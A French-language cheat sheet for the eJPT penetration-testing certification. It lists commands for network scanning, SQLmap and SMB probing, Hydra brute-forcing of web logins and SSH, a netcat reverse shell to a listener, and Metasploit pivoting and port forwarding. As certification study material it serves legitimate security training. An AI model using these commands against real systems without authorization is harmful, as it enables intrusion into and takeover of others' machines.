---
icon: globe
---

# Guide pratique de certification eJPT

{% hint style="danger" %}
L'**eJPT (eLearnSecurity Junior Penetration Tester)** est une certification d'entrée en pentesting proposée par eLearnSecurity. Elle valide les compétences fondamentales en tests d'intrusion, notamment la reconnaissance, l'exploitation de vulnérabilités et la post-exploitation. L'examen est **pratique** et consiste à compromettre un environnement simulé, ce qui le rend idéal pour les débutants souhaitant prouver leurs compétences en cybersécurité offensive.
{% endhint %}

{% embed url="https://security.ine.com/certifications/ejpt-certification/" %}

## Reconnaissance

### **Scan réseau**

Scan des équipements sur un réseau :

```bash
nmap -sn 10.10.10.10/24
arp-scan -l
masscan 10.10.10.10/24 -p1-65535 --rate=10000
```

Scan des ports ouverts sur un équipement spécifique :

{% code overflow="wrap" %}
```bash
nmap --open -sS --min-rate 2000 -p- -n -Pn -vvv 10.10.10.10
rustscan -a 10.10.10.10 --ulimit 5000
```
{% endcode %}

Scan des ports ouverts sur plusieurs équipements :

{% code overflow="wrap" %}
```bash
nmap --open -sS --min-rate 2000 -p- -n -Pn -vvv 10.10.10.10,20,30,36 -oG allPorts
```
{% endcode %}

Extraction des ports ouverts :

{% code overflow="wrap" %}
```bash
grep '[0-9]' allPorts | cut -d '/' -f1 | sort -u | xargs | tr ' '  ','
```
{% endcode %}

* Exemple de sortie : `22,80,135,445,9543,2214`

Scan détaillé des versions des services détectés :

```bash
nmap --open -sCV -p 22,80,135,445,9543,2214 10.10.10.10,20,30,36 -oN targeted
```

**Ping Sweep sur un réseau Linux**

```bash
for i in {1..254} ;do (ping -c 1 192.168.1.$i | grep "bytes from" &) ;done
```

### **Analyse des vulnérabilités**

Scan de vulnérabilités Web avec Nikto :

```bash
nikto -url http://website.com
```

Détection des vulnérabilités SQL avec SQLmap :

```bash
sqlmap -r request --dbs
```

Recherche de vulnérabilités SMB :

```bash
nmap -p445 --script"smb-vuln-*" 10.10.10.10
enum4linux -a 10.10.10.10
crackmapexec smb 10.10.10.10 --shares
```

## Exploitation

#### **Attaque par force brute avec Hydra**

**Login panel:**

{% code overflow="wrap" %}
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.10.10.10 http-post-form "/admin/admin.php:username=^USER^&password=^PASS^:Incorrect" -t 64 -F
```
{% endcode %}

**Brute-force SSH avec Hydra :**

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.10
```

## Metasploit - Pivotement et post-exploitation

### Shell inversé Metasploit

**Utilisation de Metasploit pour obtenir un accès**

```bash
msfconsole
```

Configuration d'un listener :

```bash
use multi/handler
set LHOST 10.10.10.10
set LPORT 443
run
```

Envoi d'une reverse shell avec Netcat :

```bash
nc 10.10.10.10 443 -e /bin/bash
```

Mise en arrière-plan de la session :

```bash
sessions
```

### Metasploit vers Meterpreter

**Méthode 1 - Conversion d'une shell en Meterpreter**

Chargement du module de conversion :

```bash
use shell_to_meterpreter
```

Configuration de la session et du port :

```bash
set LHOST 10.10.10.10
set lport 443
set session 1
```

Interaction avec la session Meterpreter :

```bash
sessions -i 2
```

Ajout d'une route pour accéder à un autre segment réseau :

```bash
route add 192.168.100.0/24 2
```

**Méthode 2 - Utilisation d'Autoroute**

* Chargement du module `autoroute` :

```bash
use multi/manage/autoroute
```

Configuration de la session et exécution :

```bash
set session 2
run
```

**Scan réseau depuis Metasploit**

* Scan des ports d'une machine pivotée :

```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.100.21
run
```

### **Metasploit redirection de port**

* Ajout d'un port forward pour accéder à un service distant :

```bash
sessions -i 2
portfwd add -l 8080 -p 80 -r 192.168.100.21
```

Liste des règles de redirection :

```bash
portfwd
```
